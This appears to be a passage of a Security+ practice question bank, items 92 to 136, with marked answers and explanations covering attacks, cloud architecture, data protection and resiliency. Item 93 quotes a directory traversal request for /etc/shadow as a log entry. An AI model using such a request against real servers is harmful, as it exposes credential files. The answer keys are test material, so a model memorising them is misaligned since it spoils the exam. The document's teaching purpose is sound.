A file server that normally sends about 2 GB a day to the internet sends 180 GB between 02:00 and 04:00 to a single address in a cloud hosting range. No backups, updates or replication jobs run at that hour. What does this most likely indicate?

- A. A worm on the server is scanning internal hosts
- B. The server is downloading a large update
- C. Data is being exfiltrated from the server **(correct)**
- D. The server is the target of a DDoS attack

**Explanation:** A large, unexplained outbound transfer at an unusual hour to an outside host is excessive resource consumption that points to data exfiltration. A DDoS attack floods its target with inbound traffic, but this server is sending data out, not receiving it.

Video: [Indicators of Compromise](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/indicators-of-compromise-sy0-701/) (SY0-701 stand-in)

### 93. Objective 2.5: Application Attacks

A web server's access log shows dozens of requests such as /download?file=../../../../etc/shadow from one external address, and several of them returned HTTP 200 responses. Which attack do these entries indicate?

- A. Request forgery
- B. Buffer overflow
- C. Directory traversal **(correct)**
- D. Injection

**Explanation:** Sequences of ../ move up out of the web application's folder toward system files, which is directory traversal, and the 200 responses suggest that some requests succeeded. Injection inserts commands or query syntax that the application then runs, while these requests only change a file path.

Video: [Application Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/application-attacks-sy0-701/) (SY0-701 stand-in)

### 94. Objective 2.5: Application Attacks

A customer stays signed in to an online store while reading a forum in another tab. A forum post contains a hidden image whose address is the store's change-email link with an attacker's address in it, and the email on the customer's store account changes without any action on their part. Which attack is this?

- A. Privilege escalation
- B. Session replay
- C. Cross-site request forgery **(correct)**
- D. Directory traversal

**Explanation:** The forum page made the customer's own browser send a request to the store, and the browser attached the store's session cookie, so the store accepted it as genuine; this is cross-site request forgery. A session replay reuses session data that an attacker captured, but the attacker here never saw the customer's session.

Video: [Application Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/application-attacks-sy0-701/) (SY0-701 stand-in)

### 95. Objective 2.5: Application Attacks

A company directory search page inserts whatever the user types into the name field directly into an LDAP filter. A tester enters a name made of closing parentheses and filter operators, and the page returns every account in the directory, including service accounts the search normally hides. Which attack has the tester demonstrated?

- A. Buffer overflow
- B. Replay
- C. Injection **(correct)**
- D. Directory traversal

**Explanation:** The input changed the structure of the LDAP query itself instead of being treated as data, which is injection, and validating and escaping input prevents it. Directory traversal uses sequences such as ../ to reach files outside a web server's folders and has nothing to do with queries against a directory service.

Video: [Application Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/application-attacks-sy0-701/) (SY0-701 stand-in)

### 96. Objective 2.5: Password Attacks

Over three hours, the sign-in logs show one attempt against each of 600 user accounts, all from a small range of IP addresses and spaced to stay under the lockout threshold. Most attempts fail, but a handful succeed. Which attack is this?

- A. Password spraying **(correct)**
- B. Replay attack
- C. Offline password cracking
- D. Brute force attack

**Explanation:** Password spraying tries one or two common passwords against many accounts, so no single account collects enough failures to lock. A brute force attack against one account makes many guesses in a row and would trip the lockout threshold quickly.

Video: [Password Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/password-attacks-sy0-701/) (SY0-701 stand-in)

## Domain 3: Security Architecture

### 97. Objective 3.1: Cloud Infrastructures

A company moves its order-processing servers from its own data center to virtual machines rented from an infrastructure as a service provider. An audit later finds that the guest operating systems are six months behind on security patches. Under the cloud responsibility matrix, who is responsible for patching them?

- A. The provider, because it owns and maintains the physical hosts
- B. The company and the provider equally, because every layer is shared
- C. The provider, because it runs the hypervisor beneath each VM
- D. The company, because the customer manages the OS in this model **(correct)**

**Explanation:** In infrastructure as a service, the provider secures the facilities, physical hosts and hypervisor, while the customer installs, patches and hardens the operating systems and everything above them. Owning the physical hosts makes the provider responsible for that layer only; the operating system becomes the provider's job in PaaS and SaaS, not in IaaS.

Video: [Cloud Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cloud-infrastructures-sy0-701/) (SY0-701 stand-in)

### 98. Objective 3.1: Cloud Infrastructures

An incident review finds that a company's production and staging cloud environments drifted apart because engineers changed firewall settings by hand in the provider's console. The company wants every environment built from the same reviewed definitions kept under version control. Which approach should it adopt?

- A. Multicloud deployment
- B. Serverless architecture
- C. Infrastructure as code **(correct)**
- D. Microservices

**Explanation:** Infrastructure as code describes servers, networks and firewall rules in files that are reviewed, versioned and deployed the same way every time, which removes the drift that manual console changes create. Microservices split an application into independent services, but they do not control how the underlying infrastructure is configured.

Video: [Cloud Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cloud-infrastructures-sy0-701/) (SY0-701 stand-in)

### 99. Objective 3.1: Cloud Infrastructures

A retailer rewrites its photo-resizing feature as small functions that its cloud provider runs only when a customer uploads an image. The security team asks how this serverless design changes its own responsibilities. Which statement is most accurate?

- A. The provider becomes responsible for logic flaws in the function code
- B. The team must now patch the operating system under each function
- C. The provider runs the servers; the team secures the code and its permissions **(correct)**
- D. The team must install endpoint protection inside each function instance

**Explanation:** In a serverless model the provider runs and patches the servers and operating systems, so the customer's security work shifts to the function code, its configuration and the permissions it is granted. The provider does not take on flaws in the customer's own code, so an injection bug in a function remains the retailer's to find and fix.

Video: [Cloud Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cloud-infrastructures-sy0-701/) (SY0-701 stand-in)

### 100. Objective 3.1: Cloud Infrastructures

A bank splits its monolithic online banking application into separate services for sign-in, payments and statements, each running in its own cloud instance behind an API gateway. A serious flaw is later found in the statements service. Which security benefit does this architecture provide here?

- A. The API gateway removes the need for authentication between the services
- B. The flawed service can be isolated and patched without redeploying the others **(correct)**
- C. The API gateway hides the flawed service from attackers until it is fixed
- D. All services share one set of security controls, so one fix covers them all

**Explanation:** Microservices are deployed independently, so a vulnerable service can be isolated, patched and redeployed while the rest of the application keeps running, and each service can carry its own security controls. An API gateway does not hide a flaw from attackers who send requests through it, and one shared set of controls describes the monolithic design the bank moved away from.

Video: [Cloud Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cloud-infrastructures-sy0-701/) (SY0-701 stand-in)

### 101. Objective 3.1: Network Infrastructure Concepts

A hosting provider separates its customers with VLANs on shared switches. A new government customer requires that no network device carrying its traffic be shared with any other customer, so that a configuration mistake on a shared switch cannot expose it. Which approach meets this requirement?

- A. An access control list on the shared switches
- B. Logical segmentation with a dedicated VLAN
- C. Physical segmentation with dedicated switches **(correct)**
- D. Host-based firewalls on each of its servers

**Explanation:** Physical segmentation gives the customer its own switches, so its traffic never shares hardware with other customers and a mistake on another switch cannot reach it. A dedicated VLAN is logical segmentation on the same shared hardware, which is the arrangement the customer has ruled out.

Video: [Network Infrastructure Concepts](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/network-infrastructure-concepts-sy0-701/) (SY0-701 stand-in)

### 102. Objective 3.1: Network Infrastructure Concepts

A power company's operational technology network controls its generating turbines, and a compromise could cause physical damage and long outages. The network has no business need to exchange data with any other network. Which design gives it the strongest protection from network-based attacks?

- A. An air gap **(correct)**
- B. A site-to-site VPN
- C. A screened subnet
- D. A VLAN with an access list

**Explanation:** An air gap physically separates the OT network from every other network, so there is no network path for an attacker to use, which suits systems that never need to exchange data. A dedicated VLAN with an access list is logical segmentation on shared hardware, so a misconfiguration or a compromised switch could still open a path.

Video: [Network Infrastructure Concepts](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/network-infrastructure-concepts-sy0-701/) (SY0-701 stand-in)

### 103. Objective 3.1: Other Infrastructure Concepts

A defense contractor wants to inspect every server, decide exactly when each change is made and keep all hardware inside its own buildings, so it plans to keep a new system on-premises rather than use a cloud provider. Which trade-off comes with this choice?

- A. Lower upfront cost than a comparable cloud service
- B. Full responsibility for the staff, hardware and facilities that secure it **(correct)**
- C. Faster scaling than a cloud service when demand suddenly grows
- D. Physical security of the servers handled by the hardware vendor

**Explanation:** On-premises infrastructure gives an organization full control over its systems and changes, but it must supply the people, equipment and data center space to secure them. It usually costs more up front and scales more slowly than a cloud service, because new capacity has to be bought and installed.

Video: [Other Infrastructure Concepts](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-infrastructure-concepts-sy0-701/) (SY0-701 stand-in)

### 104. Objective 3.1: Other Infrastructure Concepts

A company consolidates twelve physical servers, each with its own operating system, onto one hypervisor host as twelve virtual machines. Which security task still applies to each of the twelve systems after the move?

- A. Replacing endpoint protection with hypervisor snapshots
- B. Patching only the hypervisor, which updates every guest
- C. Patching and hardening each guest operating system **(correct)**
- D. Relying on the hypervisor in place of host-based firewalls

**Explanation:** Each virtual machine runs its own guest operating system, so every guest still needs its own patches, hardening and endpoint controls in addition to a secured hypervisor. Patching only the hypervisor protects the virtualization layer but leaves the vulnerabilities in each guest operating system untouched.

Video: [Other Infrastructure Concepts](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-infrastructure-concepts-sy0-701/) (SY0-701 stand-in)

### 105. Objective 3.1: Other Infrastructure Concepts

A hotel installs internet-connected thermostats, door sensors and smart lighting in every guest room. The vendor releases firmware updates rarely, and the devices accept only a short PIN for administration. Which design choice best limits the risk these devices pose to the hotel's business systems?

- A. Require a longer PIN on every device
- B. Place the devices on an isolated network segment **(correct)**
- C. Install endpoint protection agents on the devices
- D. Scan the devices weekly for vulnerabilities

**Explanation:** IoT devices often come from manufacturers with limited security expertise and receive few updates, so placing them on their own segment keeps an exploited device from reaching business systems. A longer PIN makes the administration page harder to guess, but it does nothing about firmware flaws the vendor never patches, and one exploited device could still reach the business network.

Video: [Other Infrastructure Concepts](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-infrastructure-concepts-sy0-701/) (SY0-701 stand-in)

### 106. Objective 3.1: Other Infrastructure Concepts

A small company's single firewall is a single point of failure. A consultant proposes a second firewall that takes over automatically, which would double hardware and support costs. The company's only internet-facing service is a brochure website that could be offline for a day without serious harm. Which decision is most reasonable?

- A. Accept the downtime risk, since the added cost outweighs the impact **(correct)**
- B. Add the second firewall, since perimeter devices need high availability
- C. Keep a spare firewall on a shelf, which gives the same uptime for less
- D. Load balance the website, which removes the need for a firewall pair

**Explanation:** High availability adds cost for extra hardware, licensing and support, so an organization weighs that cost against the impact of downtime and can accept the risk for a low-impact service such as this one. A spare firewall kept on a shelf is redundancy rather than high availability, because someone must install and configure it before traffic flows again.

Video: [Other Infrastructure Concepts](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-infrastructure-concepts-sy0-701/) (SY0-701 stand-in)

### 107. Objective 3.1: States of Data

A company based in one country plans to move its customer records to a cloud region in another country because storage there costs less. Its legal team raises a concern about the move. What is the most likely concern?

- A. The provider takes legal ownership of records stored in that country
- B. The provider's responsibility matrix no longer covers the records
- C. The records become subject to the laws of the country where they are stored **(correct)**
- D. The records can no longer be encrypted at rest by the cloud provider

**Explanation:** Data sovereignty means data is subject to the laws of the country where it is stored, so that country's regulations and court orders can reach the records, and some laws restrict where certain data may be kept. Hosting data with a provider does not transfer ownership; the company remains the data owner wherever the records are stored.

Video: [States of Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/states-of-data-sy0-701/) (SY0-701 stand-in)

### 108. Objective 3.1: Infrastructure Considerations

A ticketing site grows from four web servers to forty during a major concert sale, then shrinks back afterward. A review finds that the added servers never sent logs to the SIEM and were missing the endpoint agent. What does this show about scalability as an architecture consideration?

- A. Scaling out weakens security, so capacity should stay fixed
- B. Security controls must extend to every resource that is added **(correct)**
- C. Short-lived servers do not need monitoring or endpoint agents
- D. Added servers inherit their controls from the load balancer

**Explanation:** Scalability lets an application grow to meet demand, but security tools such as log forwarding and endpoint protection must be extended to each new resource, ideally as part of the same automated build. Servers do not inherit endpoint agents or log settings from the load balancer in front of them; each instance needs its own configuration.

Video: [Infrastructure Considerations](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/infrastructure-considerations-sy0-701/) (SY0-701 stand-in)

### 109. Objective 3.2: Secure Infrastructures

A company's public web servers sit in a screened subnet. A new application needs a database of customer orders, which the web servers will query. Where should the database server be placed?

- A. In the screened subnet beside the web servers
- B. On the internet side of the perimeter firewall
- C. In an internal zone that accepts queries from the web servers **(correct)**
- D. In the zone that holds the employee workstations

**Explanation:** Security zones group systems by trust, and a database of customer orders belongs in an internal zone where firewall rules let only the web servers reach it. Placing it in the screened subnet would expose it to the same internet-facing risk as the web servers, leaving the data one compromised server or misconfigured rule away from outsiders.

Video: [Secure Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-infrastructures-sy0-701/) (SY0-701 stand-in)

### 110. Objective 3.2: Secure Infrastructures

A company wants partners to send it large files. One design opens a new inbound port on the perimeter firewall to an internal file server. The other has partners upload through an existing HTTPS portal that already faces the internet and is hardened and monitored. Why does the security team prefer the portal design?

- A. It encrypts the files at rest on the internal file server
- B. It places the file server in the partners' security zone
- C. It adds no new entry point to the attack surface **(correct)**
- D. It removes the need to authenticate partner uploads

**Explanation:** The attack surface is the sum of the ways an attacker can reach a system, and reusing a portal that is already hardened and monitored avoids opening another inbound path that must be secured and watched. HTTPS protects files while they travel, not after they are stored, so it does not provide encryption at rest on the server.

Video: [Secure Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-infrastructures-sy0-701/) (SY0-701 stand-in)

### 111. Objective 3.2: Secure Infrastructures

A company leases two floors of a shared office building, and the network cable between its floors runs through a riser closet that other tenants' contractors can open. The company cannot control access to the closet. Which measure protects the confidentiality of data on that link if someone taps the cable?

- A. Encrypt the traffic sent across the link **(correct)**
- B. Assign the link to a dedicated VLAN
- C. Run a second cable as a redundant path
- D. Enable MAC filtering on the switch ports

**Explanation:** A tap copies traffic straight off the cable, so encrypting the data, for example with an IPsec tunnel between the floors or application-level encryption, keeps captured traffic unreadable. A dedicated VLAN separates traffic logically on the switches, but frames read from a tapped cable are still in plain text.

Video: [Secure Infrastructures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-infrastructures-sy0-701/) (SY0-701 stand-in)

### 112. Objective 3.2: Firewall Types

An online store must meet a payment card requirement to protect its checkout application from SQL injection and cross-site scripting. Its perimeter firewall already filters traffic by port. What should the company add, and where?

- A. A web application firewall in front of the checkout servers **(correct)**
- B. An access control list on the core switch near the database
- C. A web application firewall in front of employee workstations
- D. A second port-based firewall in front of the checkout servers

**Explanation:** A web application firewall inspects HTTP and HTTPS input and blocks malicious requests such as SQL injection before they reach the application, so it belongs directly in front of the checkout servers, and PCI DSS can require one for payment applications. A second port-based firewall would see the same permitted HTTPS port as the first and would not inspect what the requests contain.

Video: [Firewall Types](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/firewall-types-sy0-701/) (SY0-701 stand-in)

### 113. Objective 3.2: Network Appliances

A company's load balancer terminates TLS for its web farm and forwards decrypted requests to the web servers. The security team wants a network sensor that can read the content of client requests without decrypting anything itself. Where should the sensor collect traffic?

- A. Between the internet router and the load balancer
- B. On the management network for the load balancer
- C. On the internet side of the perimeter firewall
- D. Between the load balancer and the web servers **(correct)**

**Explanation:** Because the load balancer offloads TLS decryption, requests travel in plain text only on the segment between it and the web servers, so a sensor placed there can inspect their content. A sensor between the internet router and the load balancer sees only encrypted TLS traffic, which it cannot read without the keys.

Video: [Network Appliances](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/network-appliances-sy0-701/) (SY0-701 stand-in)

### 114. Objective 3.2: Intrusion Prevention

A hospital places an intrusion prevention system inline between its internet firewall and its patient portal. Leadership rules that keeping the portal available to patients comes first, even during an IPS failure. How should the IPS be configured to behave when it fails?

- A. Pass traffic through without inspection until it recovers **(correct)**
- B. Block all traffic on the link until it recovers
- C. Block only new connections to the portal until it recovers
- D. Send traffic to an IDS that blocks attacks until it recovers

**Explanation:** An inline device that fails open keeps passing traffic without inspection when it crashes, which preserves availability at the cost of security during the outage, matching leadership's decision. Blocking all traffic until recovery is the fail-closed behavior, which favors security and would cut patients off from the portal.

Video: [Intrusion Prevention](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/intrusion-prevention-sy0-701/) (SY0-701 stand-in)

## Domain 4: Security Operations

### 115. Objective 4.1: Port Security

Visitors in a company's lobby and conference rooms can plug laptops into wall jacks and get full network access. The company wants each jack to pass traffic only after the user or device authenticates against the corporate directory. What should it configure on the switches?

- A. 802.1X port-based network access control **(correct)**
- B. DHCP disabled on ports serving those jacks
- C. Static IP addresses for authorized laptops
- D. A separate VLAN for every wall jack

**Explanation:** 802.1X keeps a switch port from passing user traffic until the connected user or device authenticates, with the switch relaying credentials to an authentication server tied to the directory. Static IP addresses do not authenticate anything, because a visitor can type the same address into a laptop by hand.

Video: [Port Security](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/port-security-sy0-701/) (SY0-701 stand-in)

## Domain 3: Security Architecture

### 116. Objective 3.2: Secure Communication

A company opens a branch office and wants every device there to reach servers at headquarters over the internet without installing software on the devices. All traffic between the two sites must be encrypted. Which solution fits?

- A. A site-to-site IPsec tunnel between the two firewalls **(correct)**
- B. HTTPS on every web application at headquarters
- C. A remote access VPN client on each branch device
- D. An always-on VPN profile on each branch laptop

**Explanation:** A site-to-site VPN uses the firewalls or routers at each location as tunnel endpoints, so all traffic between the offices is encapsulated and encrypted with no software on the branch devices. A remote access VPN client also encrypts traffic, but it must be installed and run on every device, which the company wants to avoid.

Video: [Secure Communication](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-communication-sy0-701/) (SY0-701 stand-in)

### 117. Objective 3.2: Secure Communication

Field engineers often work from customer sites whose firewalls block all outbound traffic except HTTPS, and their IPsec VPN connections fail there. Which change lets them keep reaching the corporate network securely?

- A. Remote desktop exposed directly to the internet
- B. An SSL/TLS VPN that runs over TCP port 443 **(correct)**
- C. IPsec in transport mode instead of tunnel mode
- D. A site-to-site VPN from each customer's firewall

**Explanation:** An SSL/TLS VPN uses the same TCP port 443 as HTTPS, so it passes through firewalls that allow web traffic while still encrypting the session. IPsec in transport mode changes which parts of each packet are protected, but it is still IPsec traffic, which the customer firewalls block.

Video: [Secure Communication](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-communication-sy0-701/) (SY0-701 stand-in)

### 118. Objective 3.2: Secure Protocols

A payroll company receives employee files from its clients through an FTP server, and a packet capture shows client passwords and file contents in clear text. The company wants clients to keep a familiar file transfer workflow. Which change addresses the problem?

- A. Keep FTP and require longer passwords that change every 30 days
- B. Accept uploads through an HTTP form on the company website
- C. Move transfers to TFTP, which uses UDP and needs no client login
- D. Move transfers to SFTP, which runs inside an encrypted SSH session **(correct)**

**Explanation:** SFTP carries logins and file contents inside an SSH connection, so both are encrypted in transit while clients keep a familiar transfer process. Longer FTP passwords are still sent in clear text, so anyone capturing the traffic can read them.

Video: [Secure Protocols](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-protocols-sy0-701/) (SY0-701 stand-in)

### 119. Objective 3.2: Access Controls

A backup application runs under a service account that belongs to the domain administrators group because that was easiest during installation. The software only needs to read files on three file servers and write to one backup share. What should the administrator do?

- A. Convert the service account into an interactive user account
- B. Grant only those read and write rights and remove the admin membership **(correct)**
- C. Rename the account so attackers cannot recognize its purpose
- D. Keep the admin membership but give the account a longer password

**Explanation:** Least privilege gives an account only the permissions its job requires, so the service account should hold read rights on the three file servers and write rights on the backup share and nothing more. A longer password makes the account harder to guess, but anyone who compromises the backup application would still inherit full domain administrator rights.

Video: [Access Controls](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/) (SY0-701 stand-in)

### 120. Objective 3.2: Access Controls

A systems administrator reads email and browses the web while signed in with an account that has full administrative rights on every server. The security team asks the administrator to use a standard account for daily work and a separate account only for administration. What is the main benefit?

- A. It satisfies separation of duties for the administrator
- B. Malware from a phishing email runs with standard rights, not admin rights **(correct)**
- C. The admin account can skip MFA, since it is used less often
- D. Phishing emails can no longer reach the administrator's inbox

**Explanation:** Least privilege applies to administrators too, so doing daily work under a standard account means malware launched from an email or website runs with limited rights instead of control over every server. Separation of duties splits a task between different people, so one person holding two accounts does not provide it.

Video: [Access Controls](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/) (SY0-701 stand-in)

### 121. Objective 3.3: Data Types and Classifications

A hospital classifies its medication-dispensing schedule so that systems holding it get redundant servers and around-the-clock monitoring, because nurses cannot do their work if it is unavailable. The schedule is not secret and contains no patient names. Which classification best fits this data?

- A. Confidential
- B. Critical **(correct)**
- C. Sensitive
- D. Restricted

**Explanation:** Critical data must always be available, so its classification drives uptime controls such as redundancy and monitoring rather than secrecy. Confidential data needs added access controls to keep it private, which is not the concern for a schedule that is not secret.

Video: [Data Types and Classifications](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-types-and-classifications-sy0-701/) (SY0-701 stand-in)

### 122. Objective 3.3: Data Types and Classifications

A retailer that sells only within the United States begins storing customers' card numbers so they can check out faster on return visits. Which standard sets the security requirements the retailer must now meet for that data?

- A. GDPR
- B. NIST CSF
- C. HIPAA
- D. PCI DSS **(correct)**

**Explanation:** The Payment Card Industry Data Security Standard governs how merchants store, process and transmit cardholder data, so it applies once the retailer keeps card numbers. HIPAA protects health information held by health care organizations and their business associates, not payment card data.

Video: [Data Types and Classifications](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-types-and-classifications-sy0-701/) (SY0-701 stand-in)

### 123. Objective 3.3: States of Data

Malware on a pharmacy's checkout terminals reads card numbers from memory while the payment application processes them. The pharmacy already encrypts card data on disk and across its network. Why did that encryption fail to stop the attack?

- A. Disk encryption keys are held in memory by the application
- B. Network encryption ends at the store's perimeter firewall
- C. Card data on disk was hashed rather than encrypted
- D. Data must be readable in memory while it is being processed **(correct)**

**Explanation:** Data in use sits in memory and the processor in readable form while an application works on it, so encryption at rest and in transit does not protect it at that moment, and memory-scraping malware targets exactly that state. Where network encryption ends affects data in transit, but these attackers read the card numbers from the terminals' memory, not from the network.

Video: [States of Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/states-of-data-sy0-701/) (SY0-701 stand-in)

### 124. Objective 3.3: Protecting Data

A ride-hailing app lets riders pay without the real card number ever being stored in the app or sent to drivers' phones. For each ride, a payment service issues a single-use substitute value that only it can map back to the card. Which technique is this?

- A. Tokenization **(correct)**
- B. Obfuscation
- C. Hashing
- D. Data masking

**Explanation:** Tokenization replaces sensitive data with a token that has no value on its own, and only the token service can map it back to the real card number, so a captured token cannot be reused elsewhere. Hashing also produces a substitute value, but it is one-way, so the payment service could not recover the card number to charge it.

Video: [Protecting Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/protecting-data-sy0-701/) (SY0-701 stand-in)

### 125. Objective 3.3: Obfuscation

Help desk agents at an insurer verify callers using the last four digits of their Social Security number, but agents should never see the full number. The claims system still stores and uses the complete value. Which technique should the help desk screen apply?

- A. Encryption at rest
- B. Data masking **(correct)**
- C. Hashing
- D. Tokenization

**Explanation:** Data masking hides part of a value when it is displayed, such as all but the last four digits, while the complete value stays available to the systems that need it. Tokenization swaps the stored value itself for a substitute, but the requirement here is only to limit what agents see on screen.

Video: [Obfuscation](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/obfuscation-sy0-801/)

### 126. Objective 3.3: Protecting Data

A defense supplier wants engineers to open design files on company laptops only while the laptops are inside its two facilities. When a laptop's reported location is anywhere else, access to those files should be blocked. Which control fits?

- A. Tokenization
- B. Geofencing **(correct)**
- C. Time-of-day restrictions
- D. Data masking

**Explanation:** Geofencing uses location data such as GPS, IP subnet or nearby Wi-Fi networks to allow or deny access based on where a device is, which matches blocking design files outside the facilities. Time-of-day restrictions limit when access is allowed, not where the device is.

Video: [Protecting Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/protecting-data-sy0-701/) (SY0-701 stand-in)

### 127. Objective 3.3: Protecting Data

Developers embed an API key in their web application's client-side script and run the script through an obfuscation tool before release. They tell the security team the key is now protected. Why does the security team disagree?

- A. Obfuscated code still runs, so its key can be recovered by analysis **(correct)**
- B. Obfuscation encrypts the key, but the decryption key is public
- C. Obfuscation applies only to stored data, not to running code
- D. Obfuscation hashes the key, so the API can no longer verify it

**Explanation:** Obfuscation makes code or data hard for a person to read while it keeps working the same way, so anyone willing to analyze the script can still pull out the embedded key; it slows an attacker down but does not keep a secret safe. Obfuscation does not encrypt anything, so there is no decryption key involved.

Video: [Protecting Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/protecting-data-sy0-701/) (SY0-701 stand-in)

### 128. Objective 3.3: Hashing and Digital Signatures

A lab sends nightly result files to a partner hospital. The hospital wants a quick way to confirm that each file it receives is identical to the file the lab sent, without access to the lab's systems. Which method supports this?

- A. Comparing hashes made before and after the transfer **(correct)**
- B. Tokenizing the patient identifiers in each file
- C. Masking the sensitive fields in each file
- D. Geofencing the server that receives the files

**Explanation:** A hash is a fixed-length digest that changes completely if any part of the input changes, so matching hashes computed by the lab and by the hospital show the file arrived unaltered. Tokenizing patient identifiers protects their confidentiality, but it says nothing about whether the rest of the file changed.

Video: [Hashing and Digital Signatures](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/hashing-and-digital-signatures-sy0-801/)

### 129. Objective 3.3: Data Roles and Responsibilities

After a breach of the HR system, auditors ask who was accountable for the employee records it held. The HR director set the records' classification and approved every access request, while IT staff ran the servers and backups. Which role made the HR director accountable?

- A. Data subject
- B. Data processor
- C. Data owner **(correct)**
- D. Data custodian

**Explanation:** The data owner is the senior person accountable for a category of data, including its classification and who may use it, which describes the HR director. IT staff running the servers and backups act as data custodians, carrying out the protections the owner requires without holding that accountability.

Video: [Data Roles and Responsibilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-roles-and-responsibilities-sy0-701/) (SY0-701 stand-in)

### 130. Objective 3.3: Data Roles and Responsibilities

A hospital hires a transcription company to turn doctors' recorded notes into text. The hospital decides what is recorded and why, and the transcription company handles the recordings only as the hospital instructs. Which role does the hospital hold?

- A. Data subject
- B. Data controller **(correct)**
- C. Data processor
- D. Data custodian

**Explanation:** The data controller decides why and how personal data is processed, which is the hospital's role, while the transcription company acts as the data processor on its instructions. A data custodian protects data day to day, for example by managing storage and access, but does not decide the purpose of processing.

Video: [Data Roles and Responsibilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-roles-and-responsibilities-sy0-701/) (SY0-701 stand-in)

### 131. Objective 3.3: Data Roles and Responsibilities

A school district's registrar decides which staff may view student records. The district's storage team keeps those records on encrypted volumes, runs the nightly backups and grants access exactly as the registrar approves. Which role does the storage team fill?

- A. Data subject
- B. Data owner
- C. Data custodian **(correct)**
- D. Data controller

**Explanation:** A data custodian handles the day-to-day protection of data, such as storage, encryption, backups and enforcing access decisions, on behalf of the owner. The registrar, who decides who may view the records, is the data owner; the storage team carries out those decisions.

Video: [Data Roles and Responsibilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-roles-and-responsibilities-sy0-701/) (SY0-701 stand-in)

### 132. Objective 3.4: Resiliency

A company runs its order database on three servers that share one storage array, are aware of each other and appear to applications as a single server. Its web tier uses a separate device that spreads requests across five web servers that do not know about each other. Which terms describe these two designs?

- A. Load balancing for the database and clustering for the web tier
- B. Load balancing for both the database and the web tier
- C. Clustering for the database and load balancing for the web tier **(correct)**
- D. Clustering for both the database and the web tier

**Explanation:** Clustered servers are aware of each other, usually share storage and appear to clients as one system, which describes the database servers. A load balancer is a central device that distributes requests to servers that do not need to know about each other, so the web tier is load balanced rather than clustered.

Video: [Resiliency](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/resiliency-sy0-701/) (SY0-701 stand-in)

### 133. Objective 3.4: Resiliency

A regional insurer needs a recovery site it can bring online within a few days of a disaster. A fully mirrored facility is too expensive, and an empty building would take weeks to equip. Which option fits?

- A. A cold site
- B. A warm site **(correct)**
- C. A second rack in the primary data center
- D. A hot site

**Explanation:** A warm site has some hardware and possibly some data in place, so it costs less than a hot site and can be ready in days rather than the weeks a cold site needs. A hot site mirrors the primary data center and is ready almost immediately, but that is the expensive option the insurer has ruled out.

Video: [Resiliency](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/resiliency-sy0-701/) (SY0-701 stand-in)

### 134. Objective 3.4: Resiliency

A coastal company's primary data center and its hot site are 15 miles apart. A hurricane floods the area and takes both sites offline for a week. Which change best addresses the weakness this event exposed?

- A. Add a second internet provider at the primary data center
- B. Relocate the hot site to a region far from the primary site **(correct)**
- C. Replicate data to the hot site more often during the day
- D. Upgrade the hot site's UPS units to run for several hours

**Explanation:** Geographic dispersion places recovery sites far enough apart that one regional event, such as a hurricane or flood, is unlikely to affect both, which is an environmental consideration when choosing a site. More frequent replication keeps the hot site's data current, but it does not help when the same storm takes the hot site offline.

Video: [Resiliency](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/resiliency-sy0-701/) (SY0-701 stand-in)

### 135. Objective 3.4: Resiliency

A streaming service runs entirely with one cloud provider. When that provider suffers a widespread outage, the service is down for hours, and the board asks for a design in which no single provider's outage stops the service. Which strategy meets this goal?

- A. Operating system platform diversity
- B. Additional availability zones
- C. A multicloud architecture **(correct)**
- D. Deployment across multiple regions

**Explanation:** A multicloud design spreads the service across more than one provider, so an outage or security problem at one provider does not take everything down. Additional availability zones or regions protect against a failure in one data center or area, but the service still depends on that single provider.

Video: [Resiliency](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/resiliency-sy0-701/) (SY0-701 stand-in)

### 136. Objective 3.4: Infrastructure Considerations

An online tax-filing service sees ten times its normal traffic in the week before the filing deadline and light traffic the rest of the year. It wants cloud instances added automatically when CPU load climbs and removed when demand falls, so it pays only for what it uses. Which capability provides this?

- A. Clustering
- B. Failover
- C. Load balancing
- D. Autoscaling **(correct)**

